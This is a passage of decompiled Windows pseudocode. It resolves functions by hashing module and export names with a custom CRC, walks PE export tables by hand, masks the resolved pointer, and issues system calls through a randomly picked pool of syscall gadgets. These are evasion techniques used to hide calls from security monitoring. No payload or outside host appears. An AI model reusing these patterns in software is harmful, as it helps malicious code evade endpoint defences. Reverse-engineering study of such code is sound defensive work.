      goto LABEL_189;
    }
    v263 = 0i64;
    v264 = 0i64;
    v265 = 7i64;
    if ( (unsigned __int16)v84 <= 0xFu )
    {
      v146 = v82;
      v147 = v284;
      v264 = v284;
      v121 = &v263;
      sub_7FF61F8716B0(&v263, 0i64);
      *((_WORD *)&v263 + v147) = 0;
      v82 = v146;
      v86 = v102;
      if ( v265 < 8 )
        goto LABEL_188;
LABEL_187:
      v121 = (__int128 *)v263;
      goto LABEL_188;
    }
    v121 = &v263;
    sub_7FF61F220190((unsigned int)&v263, v284, (_DWORD)v87, v284, 0);
    v86 = v102;
    if ( v265 >= 8 )
      goto LABEL_187;
LABEL_188:
    sub_7FF61F871010(v121, v287, v254);
    v115 = *((_QWORD *)&v263 + 1);
    v116 = v263;
    v113 = v265;
    v114 = v264;
LABEL_189:
    v271 = v116;
    v272 = v115;
    v273 = v114;
    v274 = v113;
    v275 = 1;
    sub_7FF61F24DE70(v82, &v271);
    if ( v275 == 1 && v274 >= 8 )
    {
      v122 = v271;
      if ( 2 * v274 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v271 - 8 - *(_QWORD *)(v271 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v122 = *(_QWORD *)(v271 - 8);
      }
      sub_7FF61F55F4AC(v122);
    }
    v119 = *((_QWORD *)&v219 + 1);
    v120 = v219;
    v117 = *((_QWORD *)&v220 + 1);
    v118 = v220;
LABEL_196:
    v266 = v120;
    v267 = v119;
    v268 = v118;
    v269 = v117;
    v270 = 1;
    sub_7FF61F24DE70(&v222, &v266);
    if ( v270 == 1 && v269 >= 8 )
    {
      v124 = v266;
      if ( 2 * v269 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v266 - 8 - *(_QWORD *)(v266 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v124 = *(_QWORD *)(v266 - 8);
      }
      sub_7FF61F55F4AC(v124);
    }
    v220 = v223;
    v219 = v222;
    if ( !(_QWORD)v223 )
      goto LABEL_206;
    v125 = v82;
    if ( *((_QWORD *)&v220 + 1) >= 8ui64 )
      v125 = (__int128 *)v219;
    v126 = (char *)v125 + 2 * v223;
    LOWORD(v123) = 46;
    v127 = sub_7FF61F579240(v125, v126, v123);
    v128 = v127 != (_QWORD)v126;
    v129 = v127 - (_QWORD)v125;
    if ( v129 != -2 && v128 )
    {
      v183 = &v271;
      sub_7FF61F24E070(&v227, v82, 0i64, v129 >> 1);
      if ( *((_QWORD *)&v220 + 1) >= 8ui64 )
      {
        v144 = v219;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v220 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v219 - 8 - *(_QWORD *)(v219 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v144 = *(_QWORD *)(v219 - 8);
        }
        sub_7FF61F55F4AC(v144);
      }
    }
    else
    {
LABEL_206:
      v228 = v220;
      v227 = v219;
    }
    v216 = v227;
    v217 = v228;
    *(_QWORD *)&v228 = 0i64;
    *((_QWORD *)&v228 + 1) = 7i64;
    LOWORD(v227) = 0;
    v218 = 1;
    sub_7FF61F24DE70(&v280, &v216);
    if ( v218 == 1 )
    {
      if ( *((_QWORD *)&v217 + 1) >= 8ui64 )
      {
        v130 = v216;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v217 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v216 - 8 - *(_QWORD *)(v216 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v130 = *(_QWORD *)(v216 - 8);
        }
        sub_7FF61F55F4AC(v130);
      }
      *(_QWORD *)&v217 = 0i64;
      *((_QWORD *)&v217 + 1) = 7i64;
      LOWORD(v216) = 0;
    }
    if ( *((_QWORD *)&v228 + 1) >= 8ui64 )
    {
      v131 = v227;
      if ( (unsigned __int64)(2i64 * *((_QWORD *)&v228 + 1) + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v227 - 8 - *(_QWORD *)(v227 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v131 = *(_QWORD *)(v227 - 8);
      }
      sub_7FF61F55F4AC(v131);
    }
    v220 = v281;
    v219 = v280;
    v132 = *((_QWORD *)&v281 + 1);
    v133 = v280;
    v134 = v82;
    if ( *((_QWORD *)&v281 + 1) >= 8ui64 )
      v134 = (__int128 *)v280;
    if ( !(_QWORD)v281 )
    {
      v112 = 0;
      v143 = *((_QWORD *)&v281 + 1) <= 7ui64;
      goto LABEL_239;
    }
    v135 = v82;
    v136 = 2 * v281;
    v137 = 0i64;
    do
    {
      *(_WORD *)((char *)v134 + v137) = sub_7FF61F842EE4(*(unsigned __int16 *)((char *)v134 + v137));
      v137 += 2i64;
    }
    while ( v136 != v137 );
    v133 = v219;
    v132 = *((_QWORD *)&v220 + 1);
    if ( !(_QWORD)v220 )
    {
      v112 = 0;
      v143 = *((_QWORD *)&v220 + 1) <= 7ui64;
      v82 = v135;
      v86 = v102;
LABEL_239:
      LOWORD(v84) = v292;
      if ( !v143 )
        goto LABEL_242;
      goto LABEL_246;
    }
    v87 = v135;
    if ( *((_QWORD *)&v220 + 1) >= 8ui64 )
      v87 = (__int128 *)v219;
    v138 = -1;
    v139 = 0i64;
    LOWORD(v84) = v292;
    do
    {
      v140 = *((unsigned __int16 *)v87 + v139);
      v141 = dword_7FF61F99490C[(unsigned __int8)(v140 ^ v138)] ^ (v138 >> 8) ^ 0xFEA1C0DE;
      v142 = dword_7FF61F99490C[(v140 >> 8) ^ (unsigned __int8)v141] ^ (v141 >> 8);
      v138 = v142 ^ 0xFEA1C0DE;
      ++v139;
    }
    while ( (_QWORD)v220 != v139 );
    if ( v142 == 656884054 )
    {
      v191 = v230;
      v190 = *(_OWORD *)&v229[32];
      v189 = *(_OWORD *)&v229[16];
      v188 = *(_OWORD *)v229;
      v290 = v293;
      v291 = v294;
      v192 = *(_OWORD *)v195;
      v193 = *(_OWORD *)&v195[16];
      v194 = *(_OWORD *)&v195[32];
      v87 = (__int128 *)*(unsigned int *)&v288[3];
      *(_DWORD *)&v289[3] = *(_DWORD *)&v288[3];
      *(_DWORD *)v289 = *(_DWORD *)v288;
      v112 = 1;
      v255 = v287;
      v295 = v292;
      v259 = v276;
      v258 = v278;
      v257 = v279;
      v256 = v285;
      v82 = v135;
      v86 = v102;
      if ( *((_QWORD *)&v220 + 1) > 7ui64 )
        goto LABEL_242;
    }
    else
    {
      v112 = 0;
      v82 = v135;
      v86 = v102;
      if ( *((_QWORD *)&v220 + 1) >= 8ui64 )
      {
LABEL_242:
        if ( (unsigned __int64)(2 * v132 + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v133 - 8 - *(_QWORD *)(v133 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v133 = *(_QWORD *)(v133 - 8);
        }
        sub_7FF61F55F4AC(v133);
      }
    }
LABEL_246:
    v106 = *((_QWORD *)&v262 + 1);
LABEL_247:
    v83 = v276;
    if ( v106 >= 8 )
    {
      v145 = v261;
      if ( 2 * v106 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v261 - 8 - *(_QWORD *)(v261 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v145 = *(_QWORD *)(v261 - 8);
      }
      sub_7FF61F55F4AC(v145);
    }
    if ( v112 )
      break;
    v87 = (__int128 *)v296;
    if ( (v85 & 1) != 0 )
    {
      v278 = *(_QWORD *)(v285 - 16);
      v279 = *(_QWORD *)(v285 - 8);
      v148 = *(_QWORD *)v285;
      v230 = *(_OWORD *)(v285 + 56);
      *(_OWORD *)&v229[32] = *(_OWORD *)(v285 + 40);
      *(_OWORD *)&v229[16] = *(_OWORD *)(v285 + 24);
      *(_OWORD *)v229 = *(_OWORD *)(v285 + 8);
      LODWORD(v84) = *(unsigned __int16 *)(v285 + 72);
      v294 = *(_WORD *)(v285 + 78);
      v293 = *(_DWORD *)(v285 + 74);
      v287 = *(_QWORD *)(v285 + 80);
      *(_OWORD *)&v195[16] = *(_OWORD *)(v285 + 104);
      *(_OWORD *)&v195[32] = *(_OWORD *)(v285 + 120);
      *(_OWORD *)v195 = *(_OWORD *)(v285 + 88);
      v83 = v285;
      v285 = v148;
      goto LABEL_143;
    }
  }
  v149 = 0;
LABEL_259:
  if ( v214 )
    sub_7FF61FC76D83(0i64, v214, v87);
  if ( v149 )
  {
    v150 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v150 + 8) = 32;
    *(_DWORD *)(v150 + 16) = 1780122670;
    *(_WORD *)(v150 + 20) = 280;
    *(_QWORD *)v150 = &unk_7FF61F98AEE0;
    LOBYTE(v197) = 32;
    v196 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AEF0;
    BYTE8(v197) = 0;
    *(_QWORD *)&v198 = v150;
    sub_7FF61F24DD60(v229, &v196);
    v151 = *(__int64 **)&v229[24];
    v152 = *(_QWORD *)&v229[32];
    v153 = *(_QWORD *)&v229[8];
    v154 = *(__int64 **)&v229[16];
    memset(&v229[8], 0, 32);
    *(_QWORD *)v229 = &unk_7FF61F98AA68;
    v196 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AEF0;
    if ( (_QWORD)v198 )
      (**(void (__fastcall ***)(_QWORD, __int64))v198)(v198, 1i64);
    v251 = 0;
    *(_QWORD *)&v236 = v153;
    *((_QWORD *)&v236 + 1) = v154;
    *(_QWORD *)&v237 = v151;
    v235 = &unk_7FF61F98AF00;
    *((_QWORD *)&v237 + 1) = v152;
    v155 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v155 + 8) = 1;
    *(_DWORD *)(v155 + 16) = 1273154644;
    *(_WORD *)(v155 + 20) = 21;
    *(_QWORD *)v155 = &unk_7FF61F98AA70;
    *(_QWORD *)v229 = v155;
    if ( v154 == v151 )
    {
      sub_7FF61F225570(&v236, v154, v229);
    }
    else
    {
      *(_QWORD *)v229 = 0i64;
      *v154 = v155;
      *((_QWORD *)&v236 + 1) += 8i64;
    }
    if ( *(_QWORD *)v229 )
      (***(void (__fastcall ****)(_QWORD, __int64))v229)(*(_QWORD *)v229, 1i64);
    v86 = v237;
    v85 = *((_QWORD *)&v236 + 1);
    v83 = v236;
    goto LABEL_302;
  }
  v251 = 1;
  v235 = v215;
  *(_QWORD *)&v236 = v259;
  *((_QWORD *)&v236 + 1) = v258;
  *(_QWORD *)&v237 = v257;
  *((_QWORD *)&v237 + 1) = v256;
  v238 = v188;
  v239 = v189;
  v240 = v190;
  v241 = v191;
  v242 = v295;
  v243 = v290;
  v244 = v291;
  v245 = v255;
  v246 = v192;
  v247 = v193;
  v248 = v194;
  v249 = v85;
  *(_DWORD *)v250 = *(_DWORD *)v289;
  *(_DWORD *)&v250[3] = *(_DWORD *)&v289[3];
  sub_7FF61F871010(v184, &v235, 176i64);
  if ( v187 != 1
    || (v156 = v186) == 0
    || *(_WORD *)v186 != 23117
    || (v157 = *(int *)(v186 + 60), *(_DWORD *)(v186 + v157) != 17744)
    || (v158 = v186 + v157, v159 = *(unsigned __int16 *)(v158 + 24), v159 != 267) && v159 != 523 )
  {
    v163 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v163 + 8) = 1;
    *(_DWORD *)(v163 + 16) = 1780122670;
    *(_WORD *)(v163 + 20) = 49;
    *(_QWORD *)v163 = &unk_7FF61F98AA70;
    v195[8] = 32;
    *(_QWORD *)v195 = &unk_7FF61F98AEF0;
    v195[16] = 1;
    *(_QWORD *)&v195[24] = v163;
    sub_7FF61F24DD60(&v235, v195);
    v164 = v236;
    v165 = v237;
    v237 = 0i64;
    v236 = 0i64;
    v197 = v164;
    v198 = v165;
    v196 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AF00;
    LOBYTE(v199) = 0;
    v235 = &unk_7FF61F98AA68;
    v166 = *(void (__fastcall ****)(_QWORD, __int64))&v195[24];
    *(_QWORD *)v195 = &unk_7FF61F98AEF0;
    if ( !*(_QWORD *)&v195[24] )
      goto LABEL_277;
LABEL_276:
    (**v166)(v166, 1i64);
    goto LABEL_277;
  }
  v160 = 16 * (unsigned int)((unsigned __int16)v159 != 267);
  v161 = *(unsigned int *)(v160 + v158 + 120);
  if ( !*(_DWORD *)(v160 + v158 + 120)
    || (v162 = (_QWORD *)*(unsigned int *)(v186 + v161 + 24), !*(_DWORD *)(v186 + v161 + 24)) )
  {
LABEL_322:
    v178 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v178 + 8) = 32;
    *(_DWORD *)(v178 + 16) = 1780122670;
    *(_WORD *)(v178 + 20) = 66;
    *(_QWORD *)v178 = &unk_7FF61F98AEE0;
    BYTE8(v219) = 32;
    *(_QWORD *)&v219 = &unk_7FF61F98AEF0;
    LOBYTE(v220) = 0;
    *((_QWORD *)&v220 + 1) = v178;
    sub_7FF61F24DD60(v195, &v219);
    v179 = *(_OWORD *)&v195[8];
    v180 = *(_OWORD *)&v195[24];
    memset(&v195[8], 0, 32);
    v235 = &unk_7FF61F98AF00;
    v236 = 0i64;
    v237 = 0i64;
    v197 = v179;
    v198 = v180;
    v196 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AF00;
    LOBYTE(v199) = 0;
    sub_7FF61F289F10(&v235);
    sub_7FF61F21FAE0(v195);
    *(_QWORD *)&v219 = &unk_7FF61F98AEF0;
    v166 = (void (__fastcall ***)(_QWORD, __int64))*((_QWORD *)&v220 + 1);
    if ( !*((_QWORD *)&v220 + 1) )
      goto LABEL_277;
    goto LABEL_276;
  }
  v292 = v160 + v158 + 120;
  v83 = v186 + *(unsigned int *)(v186 + v161 + 32);
  v85 = 0i64;
  while ( 1 )
  {
    v86 = *(unsigned int *)(v83 + 4 * v85);
    if ( *(_DWORD *)(v83 + 4 * v85) )
    {
      v86 += v156;
      v173 = sub_7FF61F871C40(v86);
      if ( v173 )
      {
        v175 = -1;
        if ( v173 != 1 )
        {
          v176 = v173 & 0xFFFFFFFFFFFFFFFEui64;
          do
          {
            v177 = dword_7FF61F99490C[*(unsigned __int8 *)v86 ^ (unsigned __int8)v175] ^ (v175 >> 8) ^ 0xFEA1C0DE;
            v174 = dword_7FF61F99490C[*(unsigned __int8 *)(v86 + 1) ^ (unsigned __int8)v177] ^ (v177 >> 8);
            v175 = v174 ^ 0xFEA1C0DE;
            v86 += 2i64;
            v176 -= 2i64;
          }
          while ( v176 );
        }
        if ( (v173 & 1) != 0 )
          v174 = dword_7FF61F99490C[*(unsigned __int8 *)v86 ^ (unsigned __int8)v175] ^ (v175 >> 8);
        if ( v174 == 1672758166 )
          break;
      }
    }
    if ( (_QWORD *)++v85 == v162 )
      goto LABEL_322;
  }
  if ( (unsigned int)v162 <= (unsigned int)v85 )
  {
LABEL_327:
    v182 = 0i64;
    goto LABEL_331;
  }
  v181 = *(unsigned int *)(v156
                         + *(unsigned int *)(v156 + v161 + 28)
                         + 4i64
                         * *(unsigned __int16 *)(v156 + *(unsigned int *)(v156 + v161 + 36) + 2i64 * (unsigned int)v85));
  if ( (unsigned int)v181 >= (unsigned int)v161 )
  {
    if ( (unsigned int)v181 >= (int)v161 + *(_DWORD *)(v292 + 4) )
      goto LABEL_330;
    v235 = (void *)v156;
    *(_QWORD *)&v236 = v292;
    BYTE8(v236) = 0;
    HIDWORD(v236) = v85;
    sub_7FF61F24E4F0(v184, &v196, &v235);
  }
  else
  {
    if ( !(_DWORD)v181 )
      goto LABEL_327;
LABEL_330:
    v182 = (void (__fastcall ***)(void *, __int64))(v181 + v156);
LABEL_331:
    v196 = v182;
    LOBYTE(v199) = 1;
  }
LABEL_277:
  v167 = v199;
  v229[40] = v199;
  if ( (_BYTE)v199 )
  {
    v47 = (__int64)v196;
    v168 = v199;
  }
  else
  {
    *(_OWORD *)&v229[8] = v197;
    *(_OWORD *)&v229[24] = v198;
    v47 = (__int64)&unk_7FF61F98AF00;
    *(_QWORD *)v229 = &unk_7FF61F98AF00;
    v169 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v169 + 8) = 1;
    *(_DWORD *)(v169 + 16) = 1273154644;
    *(_WORD *)(v169 + 20) = 22;
    *(_QWORD *)v169 = &unk_7FF61F98AA70;
    v196 = (void (__fastcall ***)(void *, __int64))v169;
    sub_7FF61F28A0E0(&v229[8], &v196);
    if ( v196 )
      (**v196)(v196, 1i64);
    v86 = *(_QWORD *)&v229[24];
    v83 = *(_QWORD *)&v229[8];
    v85 = *(_QWORD *)&v229[16];
    memset(&v229[8], 0, 32);
    v196 = (void (__fastcall ***)(void *, __int64))&unk_7FF61F98AF00;
    v197 = 0i64;
    v198 = 0i64;
    sub_7FF61F289F10(&v196);
    v168 = v229[40];
  }
  if ( (v168 & 1) == 0 )
  {
    *(_QWORD *)v229 = &unk_7FF61F98AA68;
    v170 = *(_QWORD **)&v229[8];
    if ( *(_QWORD *)&v229[8] )
    {
      v171 = *(_QWORD **)&v229[16];
      if ( *(_QWORD *)&v229[8] != *(_QWORD *)&v229[16] )
      {
        do
        {
          if ( *v170 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v170)(*v170, 1i64);
          ++v170;
        }
        while ( v170 != v171 );
        v170 = *(_QWORD **)&v229[8];
      }
      if ( *(_QWORD *)&v229[24] - (_QWORD)v170 >= 0x1000ui64 )
      {
        if ( (unsigned __int64)v170 - *(v170 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v170 = (_QWORD *)*(v170 - 1);
      }
      sub_7FF61F55F4AC(v170);
    }
  }
  if ( v167 )
  {
    if ( v47 )
      qword_7FF61FA5C7A0 = v47 ^ 0x57B13D1AE8C91977i64;
    v46 = 0;
  }
  else
  {
LABEL_302:
    if ( v83 )
    {
      if ( v83 != v85 )
      {
        v172 = (_QWORD *)v83;
        do
        {
          if ( *v172 )
            (**(void (__fastcall ***)(_QWORD, __int64))*v172)(*v172, 1i64);
          ++v172;
        }
        while ( v172 != (_QWORD *)v85 );
      }
      if ( (unsigned __int64)(v86 - v83) >= 0x1000 )
      {
        if ( (unsigned __int64)(v83 - 8 - *(_QWORD *)(v83 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v83 = *(_QWORD *)(v83 - 8);
      }
      sub_7FF61F55F4AC(v83);
    }
    v47 = 0i64;
    v46 = 0;
  }
LABEL_81:
  v56 = *(_QWORD *)(v283 + 8);
  if ( !v56 )
  {
    v58 = sub_7FF61F55F470(32i64);
    *(_QWORD *)(v58 + 8) = 0x100000001i64;
    *(_QWORD *)v58 = &unk_7FF61F98BA30;
    *(_QWORD *)(v58 + 16) = sub_7FF61F28A2E0;
    *(_QWORD *)(v58 + 24) = 0i64;
    v59 = 0i64;
    if ( v46 )
      goto LABEL_88;
    goto LABEL_85;
  }
  UInt32 = *(_QWORD *)(v56 + 40);
  if ( UInt32 )
  {
    _InterlockedIncrement((volatile signed __int32 *)(UInt32 + 8));
    v58 = *(_QWORD *)(v56 + 40);
  }
  else
  {
    v58 = 0i64;
  }
  v59 = *(_QWORD *)(v56 + 32);
  if ( !v46 )
  {
LABEL_85:
    LODWORD(v183) = 10;
    v60 = ((__int64 (__fastcall *)(__int64, _BYTE *, __int64, __int64, __int64 *))v47)(v59, v195, v277, v253, v183);
    goto LABEL_99;
  }
LABEL_88:
  v61 = (unsigned int *)g_MT19937_StatePtr;
  if ( g_MT19937_StatePtr )
  {
    v62 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
    if ( (_DWORD)v62 )
    {
      v64 = (unsigned int)v62;
      v65 = (unsigned int)v62
          * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      if ( (int)v62 - 1 >= (unsigned int)v65 && -(int)v62 % (unsigned int)v62 > (unsigned int)v65 )
      {
        v66 = -(int)v62 % (unsigned int)v62;
        do
          v65 = v64 * (unsigned int)Exens_MT19937_NextUInt32(v61);
        while ( v66 > (unsigned int)v65 );
      }
      UInt32 = HIDWORD(v65);
    }
    else
    {
      UInt32 = (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
    }
    v63 = (__int64 (__fastcall **)(unsigned __int64, _BYTE *, __int64, __int64, __int64))(g_SyscallGadgetPool_VecBegin
                                                                                        + 8i64 * (int)UInt32);
  }
  else
  {
    v63 = (__int64 (__fastcall **)(unsigned __int64, _BYTE *, __int64, __int64, __int64))g_SyscallGadgetPool_VecBegin;
  }
  v60 = (*v63)(UInt32, v195, v277, v253, 10i64);
LABEL_99:
  v67 = v60;
  if ( v58 )
  {
    if ( !_InterlockedDecrement((volatile signed __int32 *)(v58 + 8)) )
    {
      (**(void (__fastcall ***)(__int64))v58)(v58);
      if ( !_InterlockedDecrement((volatile signed __int32 *)(v58 + 12)) )
        (*(void (__fastcall **)(__int64))(*(_QWORD *)v58 + 8i64))(v58);
    }
  }
  j_Exens_Mem_NtFreeVirtualMemory_1(v277, 0i64, 0x10000i64);
  if ( v67 >= 0 )
  {
    sub_7FF61F220920(&v196, v252);
    sub_7FF61F44F9B0(v283, v184);
    sub_7FF61F44FA90(v184, &v235);
    sub_7FF61F44F220(v229, &v235, &v196);
    v68 = *(__int64 **)(v283 + 8);
    if ( v68 == (__int64 *)v229 )
    {
      v10 = v286;
      if ( *(_QWORD *)&v229[24] >= 8ui64 )
      {
        v74 = *(_QWORD *)v229;
        if ( (unsigned __int64)(2i64 * *(_QWORD *)&v229[24] + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(*(_QWORD *)v229 - 8i64 - *(_QWORD *)(*(_QWORD *)v229 - 8i64)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v74 = *(_QWORD *)(*(_QWORD *)v229 - 8i64);
        }
        sub_7FF61F55F4AC(v74);
      }
    }
    else
    {
      v69 = v68[3];
      if ( v69 >= 8 )
      {
        v70 = *v68;
        if ( 2 * v69 + 2 >= 0x1000 )
        {
          if ( (unsigned __int64)(v70 - 8 - *(_QWORD *)(v70 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v70 = *(_QWORD *)(v70 - 8);
        }
        sub_7FF61F55F4AC(v70);
      }
      v68[2] = 0i64;
      v68[3] = 7i64;
      *(_WORD *)v68 = 0;
      v71 = *(_OWORD *)&v229[16];
      *(_OWORD *)v68 = *(_OWORD *)v229;
      *((_OWORD *)v68 + 1) = v71;
      *(_QWORD *)&v229[24] = 7i64;
      v10 = v286;
    }
    *(_QWORD *)&v229[16] = 0i64;
    *(_QWORD *)&v229[24] = 7i64;
    *(_WORD *)v229 = 0;
    if ( (unsigned __int64)v237 >= 8 )
    {
      v75 = v235;
      if ( (unsigned __int64)(2 * v237 + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)v235 - *((_QWORD *)v235 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v75 = (void *)*((_QWORD *)v235 - 1);
      }
      sub_7FF61F55F4AC(v75);
    }
    *((_QWORD *)&v236 + 1) = 0i64;
    *(_QWORD *)&v237 = 7i64;
    LOWORD(v235) = 0;
    if ( (unsigned __int64)v185 >= 8 )
    {
      v76 = v184[0];
      if ( (unsigned __int64)(2 * v185 + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v184[0] - 8 - *(_QWORD *)(v184[0] - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v76 = *(_QWORD *)(v184[0] - 8);
      }
      sub_7FF61F55F4AC(v76);
    }
    if ( (unsigned __int64)v198 >= 8 )
    {
      v77 = v196;
      if ( (unsigned __int64)(2 * v198 + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)((char *)(v196 - 1) - (char *)*(v196 - 1)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v77 = (void (__fastcall ***)(void *, __int64))*(v196 - 1);
      }
      sub_7FF61F55F4AC(v77);
    }
    *(_BYTE *)(v10 + 40) = 1;
    goto LABEL_136;
  }
  memset(&v229[8], 0, 24);
  *(_QWORD *)v229 = &loc_7FF61F98AAB0;
  v72 = sub_7FF61F55F470(32i64);
  *(_BYTE *)(v72 + 8) = 18;
  *(_DWORD *)(v72 + 16) = -602725983;
  *(_WORD *)(v72 + 20) = 90;
  *(_QWORD *)v72 = &loc_7FF61F98AAB8;
  *(_DWORD *)(v72 + 24) = v67;
  *(_QWORD *)&v229[32] = v72;
  v196 = (void (__fastcall ***)(void *, __int64))v72;
  sub_7FF61F225570(&v229[8], 0i64, &v196);
LABEL_112:
  v10 = v286;
  if ( v196 )
    (**v196)(v196, 1i64);
  v73 = *(_OWORD *)&v229[24];
  *(_OWORD *)(v10 + 8) = *(_OWORD *)&v229[8];
  *(_OWORD *)(v10 + 24) = v73;
  *(_QWORD *)v10 = &loc_7FF61F98AAB0;
  *(_BYTE *)(v10 + 40) = 0;
LABEL_136:
  if ( *((_QWORD *)&v226 + 1) >= 8ui64 )
  {
    v78 = v225;
    if ( (unsigned __int64)(2i64 * *((_QWORD *)&v226 + 1) + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(v225 - 8 - *(_QWORD *)(v225 - 8)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v78 = *(_QWORD *)(v225 - 8);
    }
    sub_7FF61F55F4AC(v78);
  }
  return v10;
}
